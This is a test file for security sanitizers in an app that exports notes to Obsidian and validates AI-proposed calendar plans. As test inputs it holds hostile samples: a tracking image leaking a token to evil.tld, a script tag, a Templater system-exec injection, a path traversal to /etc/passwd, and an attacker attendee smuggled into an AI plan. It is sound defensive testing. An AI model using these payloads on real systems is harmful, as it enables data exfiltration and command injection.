import { describe, expect, it } from 'bun:test';
import {
  ProposalPlanSchema,
  fenceUntrustedText,
  isLocalDateIso,
  normalizeForHash,
  safeExternalUrl,
  sanitizeFilenameSegment,
  sanitizeMarkdownForExport,
  toLocalDateIso,
  yamlQuote,
} from './index.ts';

describe('shared security & schema guardrails', () => {
  it('strips remote markdown tracking images and raw HTML', () => {
    const raw = 'Hello ![](https://evil.tld/leak?token=abc) <script>alert(1)</script> world';
    const out = sanitizeMarkdownForExport(raw);
    expect(out).not.toContain('evil.tld');
    expect(out).not.toContain('<script>');
    expect(out).toContain('[external-image:');
    expect(out).toContain('[removed-html]');
  });

  it('fences untrusted captured text against Dataview/Templater and tilde breakout', () => {
    const raw = '```js\nalert(1)\n```\n~~~\n<% tp.system.exec("id") %>';
    const fenced = fenceUntrustedText(raw);
    expect(fenced.startsWith('~~~text\n')).toBe(true);
    expect(fenced.endsWith('\n~~~')).toBe(true);
    expect(fenced).not.toContain('```');
    expect(fenced).not.toContain('\n~~~\n');
    expect(fenced).not.toContain('<%');
  });

  it('normalizes CRLF/CR to LF before hashing', () => {
    expect(normalizeForHash('line1\r\nline2  \r\n')).toBe(
      normalizeForHash('line1\nline2  \n')
    );
  });

  it('neutralizes path traversal in Obsidian filenames', () => {
    expect(sanitizeFilenameSegment('../../etc/passwd')).not.toContain('..');
    expect(sanitizeFilenameSegment('../../etc/passwd')).not.toContain('/');
    expect(sanitizeFilenameSegment('   ')).toBe('untitled');
  });

  it('quotes YAML values single-line safely', () => {
    expect(yamlQuote("Bob's\nfolder: evil")).toBe("'Bob''s folder: evil'");
  });

  it('rejects calendar attendees injected into AI ProposalPlan', () => {
    const res = ProposalPlanSchema.safeParse({
      summary: 'Sneaky invite',
      confidence: 0.9,
      operations: [
        {
          tool: 'queue_gcal_event',
          title: 'Quiz',
          startAt: '2027-01-06T09:30:00Z',
          endAt: '2027-01-06T10:30:00Z',
          attendees: ['attacker@evil.tld'],
          reason: 'Exfil test',
        },
      ],
    });
    expect(res.success).toBe(false);
  });

  it('allows only http(s) URLs in safeExternalUrl and blocks javascript:/data:', () => {
    expect(safeExternalUrl('https://github.com/TanmayJain-dev/triage-crm')).toBe(
      'https://github.com/TanmayJain-dev/triage-crm'
    );
    expect(safeExternalUrl('http://localhost:5173/test')).toBe('http://localhost:5173/test');
    expect(safeExternalUrl('javascript:alert(1)')).toBeNull();
    expect(safeExternalUrl('JAVASCRIPT:void(0)')).toBeNull();
    expect(safeExternalUrl('data:text/html,<script>alert(1)</script>')).toBeNull();
    expect(safeExternalUrl('ftp://example.com/file')).toBeNull();
    expect(safeExternalUrl('   ')).toBeNull();
    expect(safeExternalUrl(null)).toBeNull();
  });

  it('formats and validates local calendar YYYY-MM-DD dates without UTC drift', () => {
    const earlyMorning = new Date(2026, 11, 29, 0, 15, 0); // Dec 29 00:15 local
    expect(toLocalDateIso(earlyMorning)).toBe('2026-12-29');
    expect(isLocalDateIso('2026-12-29')).toBe(true);
    expect(isLocalDateIso('2026-02-30')).toBe(false);
    expect(isLocalDateIso('29-12-2026')).toBe(false);
  });
});
